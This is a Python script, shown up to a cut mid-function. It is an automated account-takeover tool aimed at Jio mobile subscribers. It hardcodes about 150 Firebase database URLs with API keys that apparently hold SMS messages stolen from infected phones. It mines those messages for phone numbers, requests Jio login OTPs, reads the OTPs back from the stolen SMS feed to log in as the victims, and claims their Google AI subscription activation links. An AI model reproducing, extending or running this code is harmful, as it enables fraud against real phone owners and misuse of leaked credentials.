"""
Jio Gemini Activation Scanner
Flow: All Panels → Online Devices → Unique Numbers → Then Process Links
"""
from __future__ import annotations
import csv
import html
import re
import time
from collections import Counter, defaultdict
from datetime import datetime, timezone, timedelta
from pathlib import Path
from typing import Any
from urllib.parse import unquote

import requests

# ==================== ALL FIREBASE PANELS (NEWLY EXTRACTED) ====================
FIREBASE_PANELS = [
    ("https://rto9-d2b33-default-rtdb.firebaseio.com", "AIzaSyC5pP7ZRx9h_Puc3nvbQ7-O8zzxVPXnl54"),
    ("https://bandhan2-7jan-default-rtdb.firebaseio.com", "AIzaSyCYazDpCTtEh7ONnEIqdmwlnxDh4aIIptU"),
    ("https://randi-rona-81876-default-rtdb.firebaseio.com", "AIzaSyA-sImDO8a4vS802tNgHtNFXOAIAICg5Us"),
    ("https://darknet-26b68-default-rtdb.firebaseio.com", "AIzaSyCk3w8xAO1p7ImyR937lXPReF1LfRcLMyA"),
    ("https://pmsjdj-default-rtdb.firebaseio.com", "AIzaSyBujgYtAlcvZ62NDAPezL2cnlhn6IQ6fak"),
    ("https://maxa29-f652e-default-rtdb.firebaseio.com", "AIzaSyC9pFnZUbEqZTtKbV4u-4j0VvmRJksXmQA"),
    ("https://rando-acf5a-default-rtdb.firebaseio.com", "AIzaSyC_7pBBqu9LYTi4BcXo_q7VUviWoL91V6c"),
    ("https://rnd12-17508-default-rtdb.firebaseio.com", "AIzaSyCebgvXxp2bKFFORHwHFaUJFjFnUPx7awE"),
    ("https://mun4-ff5d4-default-rtdb.firebaseio.com", "AIzaSyAi9a-fmwWg3ijYYYWW8y2LnFXP3oOduMM"),
    ("https://sanjee-9918a-default-rtdb.firebaseio.com", "AIzaSyC_7pBBqu9LYTi4BcXo_q7VUviWoL91V6c"),
    ("https://pohn-cd7ea-default-rtdb.firebaseio.com", "AIzaSyCebgvXxp2bKFFORHwHFaUJFjFnUPx7awE"),
    ("https://rajabhaya-default-rtdb.firebaseio.com", "AIzaSyBZ-NjsWo3XnO8o76MK6UMxnKLKZTU-fv0"),
    ("https://sirelech1-default-rtdb.firebaseio.com", "AIzaSyBxITCMlECPv1CWJ_wcQ4eEe0E3a55fpLs"),
    ("https://tillu-2-default-rtdb.firebaseio.com", "AIzaSyCmEW2zbIUFc2U69N1HnaRMRakymUN5zl8"),
    ("https://myapp-8228a-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://pm-kisan-22hg-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://virugoniya-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://pm110-fd2cd-default-rtdb.firebaseio.com", "AIzaSyBaRfrpgMT34W7PfayT5oJ0WheLSjEuFfs"),
    ("https://tryagainnew-58f1a-default-rtdb.firebaseio.com", "AIzaSyATn6LDSqEYPCyY-yMKDhzVBO263WmYOqY"),
    ("https://udaya-47819-default-rtdb.firebaseio.com", "AIzaSyATn6LDSqEYPCyY-yMKDhzVBO263WmYOqY"),
    ("https://pm32-28c24-default-rtdb.firebaseio.com", "AIzaSyCeNVrQ_EET8Fm-btr5rKVHMnzHOjdynAw"),
    ("https://rahulcscperosnl-default-rtdb.firebaseio.com", "AIzaSyA51lq8IG509h32yHtzaWWWzdyZNqemUkc"),
    ("https://pm-kishan-25-58b3c-default-rtdb.firebaseio.com", "AIzaSyA51lq8IG509h32yHtzaWWWzdyZNqemUkc"),
    ("https://biharnew2-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://panel-wala-v16-default-rtdb.firebaseio.com", ""),
    ("https://testingyou-2dcac-default-rtdb.firebaseio.com", ""),
    ("https://panel-wala-v27-default-rtdb.firebaseio.com", ""),
    ("https://stsfk30aug-default-rtdb.firebaseio.com", "AIzaSyDxLckcJTxaI1DHUNGnUZ_gCgodOB5zk54"),
    ("https://yono-sb41-default-rtdb.firebaseio.com", "AIzaSyDX9UHFGwO2bpImE2Hn2TtgIajvdjWS8Xg"),
    ("https://pm-kisan-15jg-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://lalanashish2-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://human-34-kumar-default-rtdb.firebaseio.com", "AIzaSyAv9bt2f9zwmI7ua1Ce5PJ2xNvQyKDnYAA"),
    ("https://hopkhfg-9981a-default-rtdb.firebaseio.com", "AIzaSyAOxY3IOIy4yjB9JqJx8mWMRXX8UqRoHXU"),
    ("https://duuu-dc41d-default-rtdb.firebaseio.com", "AIzaSyDQ_21hdN7h87WsRF4qUOVfqWYgI28r374"),
    ("https://aaaa-b3749-default-rtdb.firebaseio.com", "AIzaSyANHri0JIWEroUrloP97KGAcIOKMwT4UgU"),
    ("https://pk114-6e828-default-rtdb.firebaseio.com", "AIzaSyBfedy8Szc04wJfMBfYye5p_eQDvN0Nk9A"),
    ("https://panel-wala-v28-default-rtdb.firebaseio.com", ""),
    ("https://pintu-8921f-default-rtdb.firebaseio.com", "AIzaSyD74TOQXfWjYvfwDQ06U38xhdRUIVJ4Afs"),
    ("https://raja252525raj-4ee9a-default-rtdb.firebaseio.com", "AIzaSyCp7YJATv2jsGuH0QHZ7n2RwNQIWhNU5mM"),
    ("https://raj254346kumar-84033-default-rtdb.firebaseio.com", "AIzaSyDiiky_NvdG7tsU1MRQePT0-NuKHvVoFAQ"),
    ("https://salasali6990-1171d-default-rtdb.firebaseio.com", "AIzaSyCfzlvNg6vYgd69dcHB0dpf6H6Ipz_yZsY"),
    ("https://rahu80759-ac69b-default-rtdb.firebaseio.com", "AIzaSyCp7YJATv2jsGuH0QHZ7n2RwNQIWhNU5mM"),
    ("https://samar84900-6f084-default-rtdb.firebaseio.com", "AIzaSyDiiky_NvdG7tsU1MRQePT0-NuKHvVoFAQ"),
    ("https://lalannew5-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://gggggg-979bd-default-rtdb.firebaseio.com", "AIzaSyAFtNtxRZMX2uBuISXhbCw2SS9n2gh5S4U"),
    ("https://mera-wala-71a5e-default-rtdb.firebaseio.com", "AIzaSyB5caS3wpNz22hBSbR2jCOGoWvOufKDi_o"),
    ("https://karishmacsc-42128-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://painislv-default-rtdb.firebaseio.com", "AIzaSyCq7jDPgVCae36q7F5HbdUEB9FbluM8pDs"),
    ("https://apkdriod-f6fb9-default-rtdb.firebaseio.com", "AIzaSyBVDnh3vYAH9lnPnrrYGf1Vk7Rg030UE2A"),
    ("https://fir-1fa16-default-rtdb.firebaseio.com", "AIzaSyCTEGsutg53vY2cdFfxPRdYkniPJWPgwMA"),
    ("https://panel-wala-v11-default-rtdb.firebaseio.com", ""),
    ("https://kumarlive1-default-rtdb.firebaseio.com", "AIzaSyAD6iCJUEDvl_XFCUZ0VeiGvH571FobXMM"),
    ("https://rameshwar-7okt-default-rtdb.firebaseio.com", "AIzaSyBQbjvGvphUOGhjJlGBn7M5c8nSsJDP_XA"),
    ("https://rantaishita-f7614-default-rtdb.firebaseio.com", "AIzaSyAXeDnVzCBt7e-l1x5hb-2GZJr7wifUPDQ"),
    ("https://rtx-c9-default-rtdb.asia-southeast1.firebasedatabase.app", "AIzaSyC0D_8y2VQ5rYqfPyr-anr67ewq1MskDZg"),
    ("https://tt01-5e373-default-rtdb.firebaseio.com", "AIzaSyA0WfRv1Ckni9ZB-FJk_p8rAxdVdQAf5y0"),
    ("https://ppoi02-default-rtdb.firebaseio.com", "AIzaSyA0WfRv1Ckni9ZB-FJk_p8rAxdVdQAf5y0"),
    ("https://this-one-eb75a-default-rtdb.firebaseio.com", "AIzaSyBypXWw8cZw_mcL2DHKDKzplnWyqsWMk5s"),
    ("https://rahkiu-1da83-default-rtdb.firebaseio.com", "AIzaSyBKV27Gm5t6Pddv3kCSdEZpTA31PQBkwdc"),
    ("https://raja-bhaiya-62-default-rtdb.firebaseio.com", "AIzaSyCvvQcRRv7I9ZitcxvwV18fYG823bGxpFE"),
    ("https://sb-rex-11-default-rtdb.asia-southeast1.firebasedatabase.app", "AIzaSyBa8wRzdVyXo-MSUMbnibj8qmoOor49uUY"),
    ("https://dhheee-b95dc-default-rtdb.firebaseio.com", "AIzaSyATn6LDSqEYPCyY-yMKDhzVBO263WmYOqY"),
    ("https://panel-wala-v70-default-rtdb.firebaseio.com", ""),
    ("https://kituu36-58290-default-rtdb.firebaseio.com", "AIzaSyDvRWi_nefhdeY4ZXuEckH0bYi5HyOVGMI"),
    ("https://pvn7-a873a-default-rtdb.firebaseio.com", "AIzaSyAO1asLXmrUtTq0nY6psbAnS36prnOKCuQ"),
    ("https://u24153206-5eef6-default-rtdb.firebaseio.com", "AIzaSyC8TUeylMvF-DPjOBgiwDupKmcEcsL8zZA"),
    ("https://u40179853-987df-default-rtdb.firebaseio.com", "AIzaSyC4sqGrrj3aKQmKEZI91g0VlyLsDP4mzNY"),
    ("https://manuwa-bb70a-default-rtdb.firebaseio.com", "AIzaSyC4sqGrrj3aKQmKEZI91g0VlyLsDP4mzNY"),
    ("https://r62710898-39a8e-default-rtdb.firebaseio.com", "AIzaSyDRoMLRjH14MwjTaYZNssGhp2aM3RWEl2Q"),
    ("https://u67583339-bf0c1-default-rtdb.firebaseio.com", "AIzaSyCcp6sUxChp4C4jd6GS067BENN_Xg_78EU"),
    ("https://u58325342-dffc0-default-rtdb.firebaseio.com", "AIzaSyC8TUeylMvF-DPjOBgiwDupKmcEcsL8zZA"),
    ("https://u72749819-fa563-default-rtdb.firebaseio.com", "AIzaSyC8TUeylMvF-DPjOBgiwDupKmcEcsL8zZA"),
    ("https://chhnuk05-3188e-default-rtdb.firebaseio.com", "AIzaSyC81TxnR7owtpS22XF0eKPghr59UtFkSfw"),
    ("https://can-4-668a0-default-rtdb.firebaseio.com", "AIzaSyBER1XsLpGP1e9mHuCV9V-JcX0IgnrgG-8"),
    ("https://sbi-credit-card-27-default-rtdb.firebaseio.com", "AIzaSyDl40DXGtoi--WLHxqELfkVysT_5n-qF2k"),
    ("https://rtochallan-8579d-default-rtdb.firebaseio.com", "AIzaSyBGMNNLoTe12Ubz8r8I62JZ9cqlcdPK2F4"),
    ("https://jamtara140-73bf7-default-rtdb.firebaseio.com", "AIzaSyDWt0DHqtTb-PYAT6DDT2qvChiHGCR2WC8"),
    ("https://rtochallan8-default-rtdb.firebaseio.com", "AIzaSyCRw5p_pBC5O6Aq4vfraBwcB28uoyKDNTk"),
    ("https://colana-84ce2-default-rtdb.firebaseio.com", "AIzaSyDswt99EDO-HdTmG3U9tARSElpki13JWFo"),
    ("https://newspreding-default-rtdb.firebaseio.com", "AIzaSyDswt99EDO-HdTmG3U9tARSElpki13JWFo"),
    ("https://pm-india-07y-gu-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://ankur-2511f-default-rtdb.firebaseio.com", "AIzaSyAkkRbn57c2K1o3q9g-9Bk8bV1MBB37FkY"),
    ("https://mahanivip-kituk10-default-rtdb.firebaseio.com", "AIzaSyC3QMwY6_cT_KPr7o43gtxwzNjxqSbO5oY"),
    ("https://bossuun-default-rtdb.firebaseio.com", "AIzaSyBfQobM5HmnK6khogyF4ytOX7E9N0e_lAQ"),
    ("https://myabtar-default-rtdb.firebaseio.com", "AIzaSyDcUuVf2LFUmZZr4cUVqyjeMT4OiQrWjbg"),
    ("https://biharnew-2380d-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://pm-modi-27jff-default-rtdb.firebaseio.com", "AIzaSyC5l9wLzvEo8vPDryQM7BTWrEaMvNiB01Q"),
    ("https://u66grdgh-default-rtdb.firebaseio.com", "AIzaSyDpaPhaU-N1hD8cG1HWoZQtcF2tLsM_Kqw"),
    ("https://rmx3511uuj-default-rtdb.firebaseio.com", "AIzaSyDONMhKYFo7Liml02q7gxE_oxUrauingYg"),
    ("https://access20-3fc38-default-rtdb.firebaseio.com", "AIzaSyAJ1CpNW7uTiY01fr-jJIXSEh46OnlCWGA"),
    ("https://pm-kishan-24hguh-default-rtdb.firebaseio.com", "AIzaSyA51lq8IG509h32yHtzaWWWzdyZNqemUkc"),
    ("https://pm-kishan-23gug-default-rtdb.firebaseio.com", "AIzaSyA51lq8IG509h32yHtzaWWWzdyZNqemUkc"),
    ("https://rto91-2b27f-default-rtdb.firebaseio.com", "AIzaSyAgRUQgmgrRPIJohL5OTqc3tHg77bWtXcI"),
    ("https://lalansale-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://gsjjshdbs-default-rtdb.firebaseio.com", "AIzaSyAMx2OMDpLoa9GJ343hUG2z1F2SCnede9g"),
    ("https://yourfirebase-default-rtdb.firebaseio.com", "AIzaSnB1cdgCf8hSGRjx7sKuzfsmMQ_a2Uk2NlQ"),
    ("https://singhaana-6f199-default-rtdb.firebaseio.com", "AIzaSyD-1Gvt2cmr0mv1xoK4V9vtjVMXyJVLAvg"),
    ("https://godpanel-203f8-default-rtdb.asia-southeast1.firebasedatabase.app", "AIzaSyCs3AJDbOaOpNTmImjgF-n32I-AK7CYWMk"),
    ("https://ll04-210bd-default-rtdb.firebaseio.com", "AIzaSyBmidsWiGvfApKBHZGm2glS-MTSDK0ErAA"),
    ("https://newrtopenal-default-rtdb.asia-southeast1.firebasedatabase.app", "AIzaSyBtGUwbK2oTA_PZBEji1_YP8QQ-UrqleVM"),
    ("https://pm-kisan-13gfh-default-rtdb.firebaseio.com", "AIzaSyA51lq8IG509h32yHtzaWWWzdyZNqemUkc"),
    ("https://jamtara118-7cd20-default-rtdb.firebaseio.com", "AIzaSyDnb1rrYxnrPRFSJ3Y1qwgjrmZgOWBlYbc"),
    ("https://s85138920-87594-default-rtdb.firebaseio.com", "AIzaSyC56Erj8glA0un0ZCJ0_-5kvvKiw2lLuyg"),
    ("https://ravi-23776-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://rto-chalan-14-gyf-default-rtdb.firebaseio.com", "AIzaSyAhiU2F5EvDSq7K30pDGVUO378gdiPeYbM"),
    ("https://craxs-4c542-default-rtdb.firebaseio.com", "AIzaSyAk-Mojt4CMq_YfN91JcpNugQJENp7VaG0"),
    ("https://farhan-565bc-default-rtdb.asia-southeast1.firebasedatabase.app", "AIzaSyBcKb88YDDd9ffoDsH5EhiAJVw_ygY12pY"),
    ("https://comeback-5b876-default-rtdb.firebaseio.com", "AIzaSyD-1Gvt2cmr0mv1xoK4V9vtjVMXyJVLAvg"),
    ("https://money-ace2c-default-rtdb.firebaseio.com", "AIzaSyA6iuCQxsY5W8tw-Hu0MF3ey0j3RSniOV8"),
    ("https://vecna-82db2-default-rtdb.firebaseio.com", "AIzaSyBcKb88YDDd9ffoDsH5EhiAJVw_ygY12pY"),
    ("https://flash-v7powerengine-v7-default-rtdb.firebaseio.com", "AIzaSyD-1Gvt2cmr0mv1xoK4V9vtjVMXyJVLAvg"),
    ("https://bittu-2d39e-default-rtdb.firebaseio.com", "AIzaSyCbT2cHC05tINJ3aOku1URGlAzWTG1IS1E"),
    ("https://pmnr1newad-default-rtdb.firebaseio.com", "AIzaSyDyeSMnF_Sb9oaPoUjvW4ERov6Lq7h9CNM"),
    ("https://shoot44-default-rtdb.firebaseio.com", "AIzaSyD-GIMYxxZSX_0_VOScDcxv6BP_iwk5SYc"),
    ("https://jamtar7-95f77-default-rtdb.firebaseio.com", "AIzaSyBvx2a_aGVoH-tIA9GHE9SpsSep_nH3FS4"),
    ("https://sbi-yono-i31an-default-rtdb.firebaseio.com", "AIzaSyDXGhxslZRGq3W3aoNzZgEwPysRHh1ycXw"),
    ("https://alpha-af0d2.firebaseio.com", "AIzaSyBqQYtN5NJDttym4Gho7PAu0xvF5YvCToA"),
    ("https://fortydata-fee65-default-rtdb.firebaseio.com", "AIzaSyB8fQ43aCrhxNyBovFnQhVk04NEk-w22Zs"),
    ("https://rto-e-chall-4-default-rtdb.firebaseio.com", "AIzaSyC-U9fBwuK610sUjZ4UAwppaWzSGHv0Cfc"),
    ("https://rto3-53dc7-default-rtdb.firebaseio.com", "AIzaSyAlhszFlbcer7_k3qAqcUvonKWBIy1L6Uc"),
    ("https://annapunna-12b79-default-rtdb.firebaseio.com", "AIzaSyAW0ODNbYscLvfR8peqI7mEdf_16dArlws"),
    ("https://komaljah-default-rtdb.firebaseio.com", "AIzaSyANVndD8aVFoGpg-w5SbrHPGajrYv5wpzo"),
    ("https://dwala-3d1ff-default-rtdb.firebaseio.com", "AIzaSyCgEzi1tlT5gBTr8y9AsrDFtrlRbDJ2D4w"),
    ("https://pinkyrani-default-rtdb.firebaseio.com", "AIzaSyAW0ODNbYscLvfR8peqI7mEdf_16dArlws"),
    ("https://binacallwalahe-default-rtdb.asia-southeast1.firebasedatabase.app", "AIzaSyANVndD8aVFoGpg-w5SbrHPGajrYv5wpzo"),
    ("https://rto-chalan-b10ad-default-rtdb.firebaseio.com", "AIzaSyA_ANW8Ix3CCwkSH2ObCvZ5CIPhugARLyU"),
    ("https://challan-758d1-default-rtdb.asia-southeast1.firebasedatabase.app", "AIzaSyBXJdXWfTCC4tSqD0nYXUbXaSISKhtjnrc"),
    ("https://u2519579-a31aa-default-rtdb.firebaseio.com", ""),
    ("https://juhiishita786-67829-default-rtdb.firebaseio.com", "AIzaSyD74TOQXfWjYvfwDQ06U38xhdRUIVJ4Afs"),
    ("https://imdum-6e873-default-rtdb.firebaseio.com", "AIzaSyDwlB7sv1VxT48TF07WfRrJcB0VsNIx-vA"),
    ("https://projectsb0810-default-rtdb.firebaseio.com", "AIzaSyD74TOQXfWjYvfwDQ06U38xhdRUIVJ4Afs"),
    ("https://customer03support-default-rtdb.firebaseio.com", "AIzaSyDmYAQsN4RvmlA5kPCtwHBQm6pF30CTSqg"),
    ("https://ultra381144-d1af5-default-rtdb.firebaseio.com", "AIzaSyBpEYUVTKPgP0VhUDXXvXb_-HG5S9ORAwA"),
    ("https://u75887828-b5a63-default-rtdb.firebaseio.com", "AIzaSyC8TUeylMvF-DPjOBgiwDupKmcEcsL8zZA"),
    ("https://panel123628-default-rtdb.firebaseio.com", "AIzaSyCdjsUK2gvAxr1Lj0zmWEiiHSzOjEBYxyE"),
    ("https://master89812-b77a6-default-rtdb.firebaseio.com", "AIzaSyD8dtVPCyRtNPCJ8m3I7qmuiJy1ZYNCOgs"),
    ("https://siwanikumar923420-2e01f-default-rtdb.firebaseio.com", "AIzaSyBUKtg-eoK5b5rt8tpLaQbiSSS-z0H8woM"),
    ("https://m90910540-a4e00-default-rtdb.firebaseio.com", "AIzaSyC_7pBBqu9LYTi4BcXo_q7VUviWoL91V6c"),
    ("https://rajkumar8822556644-407f5-default-rtdb.firebaseio.com", "AIzaSyD8dtVPCyRtNPCJ8m3I7qmuiJy1ZYNCOgs"),
    ("https://m05960864-6140e-default-rtdb.firebaseio.com", "AIzaSyBUKtg-eoK5b5rt8tpLaQbiSSS-z0H8woM"),
    ("https://chfjfj-c2857-default-rtdb.firebaseio.com", "AIzaSyCAD1dGu5emRyr5YpnmLvwqffaK78hjAFI"),
    ("https://ajna-20fc4-default-rtdb.firebaseio.com", "AIzaSyBvV-6_8EWagib0G3Y8Fku9m84wREi6qNw"),
    ("https://jamtara181-default-rtdb.firebaseio.com", "AIzaSyCv4JJw_4ruIYnNjwuWqnvmk4FZz1n7F4M"),
    ("https://cs23-9e709-default-rtdb.firebaseio.com", "AIzaSyDxO9A4l4OBnDT9ef5iOkLN1nLDjHLvksw"),
    ("https://rc-39-15-default-rtdb.firebaseio.com", "AIzaSyBSbWYMdNYM-0tCYdY-kizOpvzonPW_-1s"),
    ("https://rto68-1a61f-default-rtdb.firebaseio.com", "AIzaSyAnHZDFBA-ltHIoILP1O55aMX5wwaTRfrg"),
]

MESSAGE_SCAN_LIMIT = 100
OTP_TIMEOUT = 15
POLL_INTERVAL = 1

LINKS_FILE = Path("gemini_activation_links.txt")
RESULTS_FILE = Path("gemini_results.csv")

CHECK_NUMBER_URL = "https://www.jio.com/api/jio-recharge-service/recharge/mobility/number/{mobile}"
SEND_OTP_URL = "https://www.jio.com/api/jio-login-service/login/sendOtp"
VERIFY_OTP_URL = "https://www.jio.com/api/jio-login-service/login/validateOtp"
AUTH_URL = "https://www.jio.com/api/jio-authenticate-service/authenticate/authJsonData"
NAVIGATE_URL = "https://www.jio.com/api/jio-ott-service/ott/subscription/navigate/Z0241"
ACTIVATE_URL = "https://www.jio.com/api/jio-ott-service/ott/subscription/activate/Z0241?source=JIO"
GOOGLE_URL = "https://www.jio.com/api/jio-ott-service/ott/subscription/google-ai"
SUBMIT_URL = "https://www.jio.com/api/jio-ott-service/ott/submission/submit"
GOOGLE_PAGE = "https://www.jio.com/selfcare/googleai/?header=no&type=Z0241&source=JIO"

NUMBER_PATTERNS = (
    re.compile(r"(?i)\bjio\s*(?:number|no[.]?)\s*[:=-]?\s*(?:[+]91)?([6-9]\d{9})"),
    re.compile(r"(?i)\brecharge(?:\s+now)?\s+jio\s+no[.]?\s*[:=-]?\s*(?:[+]91)?([6-9]\d{9})"),
)

OTP_WORD_PATTERN = re.compile(r"(?i)\botp\b|one[ -]?time password")
OTP_PATTERN = re.compile(r"(?<!\d)(\d{6})(?!\d)")

ACTIVATION_PATTERN = re.compile(
    r"https?://serviceactivation[.]google[.]com/subscription/new/"
    r"(?P<token>[A-Za-z0-9_-]{50,})(?P<padding>={0,2})",
    re.IGNORECASE,
)

RESULT_FIELDS = (
    "serial_number",
    "device_id",
    "mobile_number",
    "status",
    "activation_url",
    "nepal_date",
    "nepal_time",
)

# ==================== TIMEZONE HANDLING ====================
def get_nepal_time() -> tuple[str, str]:
    """Get Nepal time without requiring tzdata"""
    utc_now = datetime.now(timezone.utc)
    nepal_offset = timedelta(hours=5, minutes=45)
    nepal_time = utc_now + nepal_offset
    return nepal_time.strftime("%Y-%m-%d"), nepal_time.strftime("%I:%M:%S %p")

# ==================== URL CLEANUP ====================
def clean_firebase_url(url: str) -> str:
    """Clean Firebase URL by removing spaces and invalid characters"""
    url = url.strip()
    url = url.replace(" ", "")
    if "firebaseio.com" in url and not url.startswith("https://"):
        url = "https://" + url
    return url

def clean_firebase_key(key: str) -> str:
    """Clean Firebase key by removing spaces and invalid characters"""
    key = key.strip()
    key = key.replace(" ", "")
    if key.startswith("http"):
        return ""
    return key

# ==================== VALIDATE PANELS ====================
def validate_panels():
    """Filter out invalid panel entries"""
    valid_panels = []
    seen = set()
    for base_url, firebase_key in FIREBASE_PANELS:
        base_url = clean_firebase_url(base_url)
        firebase_key = clean_firebase_key(firebase_key)
        
        if not base_url or "firebaseio.com" not in base_url:
            continue
        
        key = (base_url, firebase_key)
        if key in seen:
            continue
        seen.add(key)
        valid_panels.append((base_url, firebase_key))
    
    return valid_panels

# ==================== RETRY MECHANISM ====================
def firebase_get_with_retry(session: requests.Session, base_url: str, key: str, path: str, params: dict[str, Any] | None = None, max_retries: int = 3) -> Any:
    """Firebase GET with retry logic"""
    query = {}
    if key and not key.startswith("http"):
        query["auth"] = key
    if params:
        query.update(params)
    
    for attempt in range(max_retries):
        try:
            response = session.get(
                f"{base_url}/{path.strip('/')}.json",
                params=query,
                timeout=20
            )
            response.raise_for_status()
            return response.json()
        except (requests.RequestException, ValueError) as e:
            if attempt == max_retries - 1:
                raise
            time.sleep(1 * (attempt + 1))
    return {}

def firebase_get(session: requests.Session, base_url: str, key: str, path: str, params: dict[str, Any] | None = None) -> Any:
    """Firebase GET with proper error handling"""
    try:
        return firebase_get_with_retry(session, base_url, key, path, params)
    except Exception as e:
        print(f"Firebase error: {e}")
        return {}

def latest_messages(session: requests.Session, base_url: str, key: str, device_id: str, limit: int) -> dict[str, dict[str, Any]]:
    """Get latest messages for a device"""
    try:
        data = firebase_get(
            session, base_url, key, f"messages/{device_id}",
            {"orderBy": '"$key"', "limitToLast": max(1, limit)}
        )
        if not isinstance(data, dict):
            return {}
        return {name: value for name, value in data.items() if isinstance(value, dict)}
    except Exception:
        return {}

def normalize_mobile(value: Any) -> str | None:
    """Normalize mobile number to 10 digits"""
    digits = re.sub(r"\D", "", str(value or ""))
    if len(digits) > 10 and digits.startswith("91"):
        digits = digits[-10:]
    return digits if re.fullmatch(r"[6-9]\d{9}", digits) else None

def number_candidates(messages: dict[str, dict[str, Any]]) -> set[str]:
    """Extract number candidates from messages"""
    found: set[str] = set()
    for item in messages.values():
        sim_info = item.get("simInfo")
        if isinstance(sim_info, dict):
            mobile = normalize_mobile(sim_info.get("phoneNumber"))
            if mobile:
                found.add(mobile)
        mobile = normalize_mobile(item.get("phoneNumber"))
        if mobile:
            found.add(mobile)
        body = str(item.get("message", ""))
        for pattern in NUMBER_PATTERNS:
            found.update(pattern.findall(body))
    return found

def firebase_session() -> requests.Session:
    """Create a Firebase session"""
    session = requests.Session()
    session.headers.update({
        "Accept": "application/json",
        "Cache-Control": "no-cache",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    })
    return session

def jio_session() -> requests.Session:
    """Create a Jio session"""
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Origin": "https://www.jio.com",
        "Referer": "https://www.jio.com/selfcare/login/",
    })
    return session

def response_json(response: requests.Response) -> dict[str, Any]:
    """Parse response as JSON"""
    try:
        data = response.json()
    except ValueError:
        return {}
    return data if isinstance(data, dict) else {}

def response_error(response: requests.Response) -> bool:
    """Check if response indicates error"""
    if not response.ok:
        return True
    data = response_json(response)
    if data.get("errorMessage") or data.get("error"):
        return True
    return str(data.get("status", "")).lower() in {"failed", "failure", "error", "false"}

def is_jio_number(session: requests.Session, mobile: str) -> bool:
    """Check if number is a Jio number"""
    try:
        response = session.get(CHECK_NUMBER_URL.format(mobile=mobile), timeout=20)
    except requests.RequestException:
        return False
    data = response_json(response)
    return not response_error(response) and bool(data.get("primaryService"))

def send_otp(session: requests.Session, mobile: str) -> bool:
    """Send OTP to mobile number"""
    try:
        response = session.post(
            SEND_OTP_URL,
            json={"mobileNumber": mobile, "loginFlowType": "MOBILE", "alternateNumber": ""},
            timeout=20,
        )
    except requests.RequestException:
        return False
    return not response_error(response)

def verify_otp(session: requests.Session, mobile: str, otp: str) -> bool:
    """Verify OTP"""
    try:
        response = session.post(
            VERIFY_OTP_URL,
            json={"mobileNumber": mobile, "otp": otp},
            timeout=20
        )
    except requests.RequestException:
        return False
    return not response_error(response)

def message_order(key: str, item: dict[str, Any]) -> int:
    """Get message order"""
    for value in (item.get("id"), item.get("timestamp"), key):
        try:
            return int(value)
        except (TypeError, ValueError):
            continue
    return 0

def wait_for_otp(firebase: requests.Session, base_url: str, key: str, device_id: str, known_keys: set[str], jio: requests.Session, mobile: str) -> bool:
    """Wait for OTP message and verify it"""
    used: set[str] = set()
    deadline = time.monotonic() + OTP_TIMEOUT
    while time.monotonic() < deadline:
        try:
            messages = latest_messages(firebase, base_url, key, device_id, 20)
        except requests.RequestException:
            time.sleep(POLL_INTERVAL)
            continue
        candidates: list[tuple[int, str, str]] = []
        for message_key, item in messages.items():
            if message_key in known_keys or message_key in used:
                continue
            body = str(item.get("message", ""))
            if not OTP_WORD_PATTERN.search(body):
                continue
            match = OTP_PATTERN.search(body)
            if match:
                candidates.append((message_order(message_key, item), message_key, match.group(1)))
        if candidates:
            _, message_key, otp = max(candidates)
            used.add(message_key)
            if verify_otp(jio, mobile, otp):
                return True
        time.sleep(POLL_INTERVAL)
    return False

def activation_url(value: str) -> str:
    """Extract activation URL from text"""
    text = html.unescape(value or "")
    for _ in range(4):
        decoded = unquote(text)
        if decoded == text:
            break
        text = decoded
    match = ACTIVATION_PATTERN.search(text)
    if not match:
        return ""
    return "https://serviceactivation.google.com/subscription/new/" + match.group("token") + match.group("padding")

def already_active(value: str) -> bool:
    """Check if already active"""
    normalized = " ".join((value or "").lower().replace("_", " ").split())
    return any(phrase in normalized for phrase in (
        "already active", "already activated", "already redeemed",
        "already claimed", "already availed"
    ))

def api_message(data: dict[str, Any]) -> str:
    """Extract API message"""
    for name in ("errorMessage", "responseMessage", "responseMsg", "message"):
        if data.get(name):
            return str(data[name])
    return ""

def get_activation(session: requests.Session) -> tuple[str, str]:
    """Get activation URL"""
    dashboard_headers = {"Accept": "*/*", "Referer": "https://www.jio.com/selfcare/dashboard/"}
    offer_headers = {"Accept": "*/*", "Referer": GOOGLE_PAGE}
    try:
        auth_response = session.get(AUTH_URL, headers=dashboard_headers, timeout=20)
        auth_data = response_json(auth_response)
        if not auth_response.ok or str(auth_data.get("loginFlag", "")).lower() != "true":
            return "api_session_invalid", ""
        session.get(NAVIGATE_URL, headers=dashboard_headers, timeout=20)
        activate_response = session.get(ACTIVATE_URL, headers=offer_headers, timeout=20)
        activate_data = response_json(activate_response)
        if already_active(api_message(activate_data)):
            return "already_active", ""
        if not activate_response.ok or str(activate_data.get("errorCode", "200")) != "200":
            return "activation_api_failed", ""
        google_response = session.get(GOOGLE_URL, headers=offer_headers, timeout=20)
        google_data = response_json(google_response)
        if already_active(api_message(google_data)):
